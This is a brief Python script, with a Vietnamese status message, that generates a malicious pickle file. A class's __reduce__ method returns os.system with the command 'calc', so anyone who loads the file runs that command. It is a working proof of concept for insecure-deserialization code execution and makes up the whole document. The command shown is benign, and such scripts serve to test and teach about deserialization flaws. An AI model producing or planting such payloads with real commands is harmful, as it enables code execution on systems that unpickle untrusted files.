import pickle
import os

class RCE:
    def __reduce__(self):
        return (os.system, ("calc",)) 

payload = pickle.dumps(RCE())

with open("/payload_deserialize/ts.pickle", "wb") as f:
    f.write(payload)

print("✅ File Pickle độc hại đã được tạo: ts.pickle")
